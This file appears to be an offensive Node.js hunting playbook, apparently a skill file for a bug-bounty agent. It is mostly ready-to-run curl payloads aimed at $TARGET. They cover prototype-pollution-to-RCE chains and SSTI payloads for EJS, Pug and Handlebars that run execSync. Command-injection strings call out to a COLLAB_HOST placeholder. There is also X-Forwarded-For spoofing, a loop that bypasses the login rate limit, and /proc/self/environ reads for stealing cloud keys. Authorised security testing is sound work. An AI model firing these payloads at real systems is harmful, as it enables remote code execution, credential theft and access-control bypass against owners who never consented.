---
name: hunt-nodejs
description: Hunt Node.js specific vulnerabilities — Prototype Pollution → RCE chains (lodash/merge/assign), Express trust proxy misconfiguration, child_process/eval injection, template engine SSTI (EJS/Pug/Handlebars), path traversal in file servers, require() injection, environment variable exfil via /proc/self/environ. Use when target runs Node.js/Express/Fastify/NestJS/Koa.
sources: snyk_research, portswigger_research, cve_database
report_count: 0
---

# HUNT-NODEJS — Node.js Specific Vulnerabilities

## Crown Jewel Targets

Prototype Pollution reaching a sink in Node.js backend = Critical RCE.

**Highest-value chains:**
- **Prototype Pollution → RCE** — `__proto__` injection via `lodash.merge` / `Object.assign` → polluted prototype reaches `child_process.exec` or `vm.runInNewContext` sink
- **Express trust proxy** — `app.set('trust proxy', true)` without validation → attacker sets `X-Forwarded-For` to bypass IP allowlists or rate limits
- **EJS/Pug SSTI** — template engine receives user input → `{{= process.mainModule.require('child_process').execSync('id') }}`
- **`child_process` injection** — user input interpolated into shell command string → OS command injection
- **`require()` path traversal** — attacker-controlled module path → load arbitrary file as JS

---

## Attack Surface Signals

```
X-Powered-By: Express           Confirms Express.js
Node.js in error messages        Runtime detected
package.json exposed             Dependency list + versions
/proc/self/environ accessible    Environment variable exfil
Error stack traces with .js paths  Node.js confirmed
__proto__ in JSON accepted        Prototype pollution candidate
```

---

## Phase 1 — Fingerprint

```bash
# Confirm Node.js/Express
curl -sI https://$TARGET/ | grep -i "x-powered-by\|nodejs\|express"

# Check for package.json / node_modules exposure
curl -s "https://$TARGET/package.json"
curl -s "https://$TARGET/package-lock.json"
curl -s "https://$TARGET/node_modules/.package-lock.json"

# Error-based version detection
curl -s "https://$TARGET/nonexistent-path-xyz" | grep -i "node\|express\|cannot GET"
```

---

## Phase 2 — Prototype Pollution Detection

Detection payloads (`__proto__`/`constructor.prototype` via JSON body and qs-parsed query) and confirmation discipline → **`hunt-prototype-pollution`**. Node-specific entry points: Express `express.json()`/`qs` (query `?__proto__[x]=y`), and `_.merge`/`_.defaultsDeep`/`Object.assign` in request handlers. Confirm by reading back a polluted key on an unrelated response before chaining. The Node value-add below is reaching a **server-side RCE sink** from that pollution:

---

## Phase 3 — Prototype Pollution → RCE Chain

```bash
# If pollution is confirmed, attempt to reach dangerous sinks

# Sink 1: child_process via options.shell pollution
curl -s -X POST https://$TARGET/api/update \
  -H "Content-Type: application/json" \
  -d '{
    "__proto__": {
      "shell": "node",
      "NODE_OPTIONS": "--require /proc/self/fd/0",
      "env": {"NODE_OPTIONS": "--inspect=COLLAB_HOST"}
    }
  }'

# Sink 2: lodash template pollution (CVE-2021-23337)
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"sourceURL": "\nreturn process.mainModule.require(\"child_process\").execSync(\"id\").toString()//"}}'

# Sink 3: ejs template options pollution
# If EJS is used for rendering, pollute the `opts.escapeXML` or `opts.outputFunctionName`
curl -s -X POST https://$TARGET/api/template \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"outputFunctionName": "x;process.mainModule.require(\"child_process\").execSync(\"curl COLLAB_HOST/pp-rce\");x"}}'

# OOB confirmation — check Interactsh for callback
```

---

## Phase 4 — Express Trust Proxy Abuse

```bash
# If Express has trust proxy enabled, X-Forwarded-For is trusted
# Test: does spoofed IP bypass IP-based rate limiting or allowlist?

# Spoof IP to 127.0.0.1 (localhost bypass)
curl -s -X POST https://$TARGET/api/admin/action \
  -H "X-Forwarded-For: 127.0.0.1" \
  -H "Content-Type: application/json" \
  -d '{"action": "test"}'

# Spoof to internal IP range
curl -s -X POST https://$TARGET/api/internal \
  -H "X-Forwarded-For: 10.0.0.1" \
  -H "X-Real-IP: 10.0.0.1"

# Rate limit bypass via rotating fake IPs
for i in $(seq 1 50); do
  curl -s https://$TARGET/api/login \
    -H "X-Forwarded-For: 1.2.3.$i" \
    -d '{"email":"admin@test.com","password":"wrong"}' \
    -o /dev/null -w "$i: %{http_code}\n"
done
```

---

## Phase 5 — Template Engine SSTI (EJS / Pug / Handlebars)

SSTI detection/evaluation discipline → **`hunt-ssti`**; these are the Node engine-specific RCE payloads once you confirm user input reaches the template.

```bash
# EJS SSTI — if user input reaches EJS template context
# Test basic: <%= 7*7 %> should return 49
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "<%= 7*7 %>"}'

# EJS RCE payload
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "<%= process.mainModule.require(\"child_process\").execSync(\"id\").toString() %>"}'

# Pug SSTI
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "- var x = root.process\n= x.mainModule.require(\"child_process\").execSync(\"id\")"}'

# Handlebars — prototype pollution via template
curl -s -X POST https://$TARGET/api/render \
  -H "Content-Type: application/json" \
  -d '{"template": "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push \"return process.mainModule.require(childprocess).execSync(id)\"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}"}'
```

---

## Phase 6 — child_process Command Injection

Node sink specifics: `child_process.exec`/`execSync` interpolate a shell string (injectable); `execFile`/`spawn` do not unless `{shell:true}`. Generic OS-command-injection payloads and OOB confirmation → **`hunt-rce`**.

```bash
# Look for endpoints that run shell commands with user input
# Signals: /api/convert, /api/exec, /api/ping, /api/scan

# Basic injection test
curl -s "https://$TARGET/api/ping?host=127.0.0.1;id"
curl -s "https://$TARGET/api/convert?file=test.pdf;curl+COLLAB_HOST/ci"
curl -s -X POST https://$TARGET/api/exec \
  -H "Content-Type: application/json" \
  -d '{"command": "ls", "args": ["&&", "curl", "COLLAB_HOST/ci"]}'

# OOB via DNS
curl -s "https://$TARGET/api/dns?host=\$(curl+COLLAB_HOST/dns-ci).example.com"
```

---

## Phase 7 — /proc/self/environ Exfil

Requires a path-traversal/LFI primitive first (traversal payloads, encoding bypass → **`hunt-lfi`**); `/proc/self/environ` is the Node-specific high-value target because secrets live in `process.env`.

```bash
# If LFI exists on Node.js app, /proc/self/environ leaks env vars
curl -s "https://$TARGET/api/file?path=/proc/self/environ"
curl -s "https://$TARGET/api/read?file=../../../../proc/self/environ"

# Also check:
curl -s "https://$TARGET/api/file?path=/proc/self/cmdline"  # full command line
curl -s "https://$TARGET/api/file?path=/proc/self/cwd"       # working directory
```

---

## Chain Table

| Node.js finding | Chain to | Impact |
|----------------|----------|--------|
| Prototype pollution confirmed | Find RCE sink (child_process, eval) | Critical RCE |
| Express trust proxy | Bypass IP allowlist / rate limit | Auth bypass / DoS bypass |
| SSTI in template engine | OS command execution | Critical RCE |
| child_process injection | `id && curl COLLAB_HOST` | Critical RCE |
| /proc/self/environ via LFI | AWS_ACCESS_KEY_ID leaked | Cloud compromise |

---

## Validation

✅ Prototype pollution: key appears in subsequent API responses without being sent
✅ RCE chain: OOB callback received OR `id` output in response
✅ Trust proxy: spoofed IP accepted, bypasses rate limit or allowlist

**Severity:**
- Prototype pollution → RCE: Critical
- SSTI → RCE: Critical
- child_process injection: Critical
- Trust proxy → rate limit bypass: Medium
- /proc/self/environ exfil: High (if cloud keys present)

---

## Related Skills & Chains

- **`hunt-prototype-pollution`** — detection/confirmation of `__proto__` pollution; return here for the Node RCE sinks (Phase 3).
- **`hunt-ssti`** — template-injection detection; Phase 5 holds the EJS/Pug/Handlebars RCE payloads.
- **`hunt-rce`** — `child_process` command injection and the terminal RCE of every chain above.
- **`hunt-lfi`** — path-traversal primitive that enables Phase 7 `/proc/self/environ` env exfil.
- **`hunt-host-header`** / **`hunt-brute-force`** — `trust proxy` + spoofed `X-Forwarded-For` for IP-allowlist / rate-limit bypass.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### NodeMedic-FINE: Auto Detection and Exploit Synthesis for Node.js Vulns (2025)
- **What:** automated taint analysis tool that finds and generates working exploits for Node.js package vulnerabilities
- **When to use:** when auditing Node.js dependencies or hunting for 0days in npm packages used by the target
- **Key insight:** identifies taint flows from HTTP input to dangerous sinks (`eval`, `child_process.exec`, `fs` operations) automatically; the same sink patterns are what you grep for manually
- URL: https://www.ndss-symposium.org/ndss-paper/nodemedic-fine-automatic-detection-and-exploit-synthesis-for-node-js-vulnerabilities/

### The Secret Parameter, LFR, and Potential RCE in NodeJS Apps (2021)
- **What:** hidden Express.js parameters that enable Local File Read → RCE via view engine abuse
- **When to use:** Express.js apps using template engines (EJS, Pug, Handlebars, Nunjucks)
- **Key insight:** Express `res.render()` accepts undocumented options like `settings['view options']` and `settings.views`; injecting `settings[view options][outputFunctionName]` in EJS achieves RCE via prototype pollution of render options
- URL: https://blog.shoebpatel.com/2021/01/23/The-Secret-Parameter-LFR-and-Potential-RCE-in-NodeJS-Apps/

### Silent Spring: Prototype Pollution → RCE in Node.js (2022)
- **What:** systematic discovery of prototype pollution to RCE gadgets in Node.js core and popular packages
- **When to use:** when you've confirmed prototype pollution (`__proto__` write) and need the RCE sink
- **Key insight:** 11 universal RCE gadgets found in Node.js internals — `child_process` spawn options (`shell`, `env.NODE_OPTIONS`), `require()` resolution, and `vm` module; pollution of `mainModule.constructor._extensions['.js']` achieves code execution on next `require()`
- URL: https://arxiv.org/abs/2207.11171

### Undefined-oriented Programming: Proto Pollution Gadgets in Template Engines (2024)
- **What:** systematic gadget discovery in Node.js template engines (EJS, Pug, Nunjucks, Handlebars, Mustache)
- **When to use:** target uses a JS template engine AND you have prototype pollution or parameter injection
- **Key insight:** polluting `Object.prototype.type`, `Object.prototype.client`, or engine-specific options yields XSS or RCE; each engine has distinct gadget chains documented
- URL: https://yinzhicao.org/UoP/UoP-Oakland.pdf

### Node.JS Request Smuggling (2016)
- **What:** HTTP request smuggling via Node.js HTTP parser quirks
- **When to use:** Node.js behind a reverse proxy (nginx, Apache, HAProxy, CDN)
- **Key insight:** Node's HTTP parser accepts malformed `Transfer-Encoding` values that upstream proxies ignore, creating CL.TE desync; also accepts `\r\n` inside header values for header injection
- URL: https://tarq.net/posts/node-js-request-smuggling/

### Abusing Hidden Properties to Attack the Node.js Ecosystem (2021)
- **What:** hidden property abuse — injecting internal/undocumented object properties to bypass security checks
- **When to use:** Express/Koa/Fastify apps that pass user objects through middleware chains
- **Key insight:** properties like `__proto__`, `constructor`, `toString`, and framework-internal keys (`_readableState`, `_events`) can be injected via JSON body to corrupt internal state; distinct from prototype pollution — targets instance properties, not the prototype chain
- URL: https://www.usenix.org/conference/usenixsecurity21/presentation/xiao
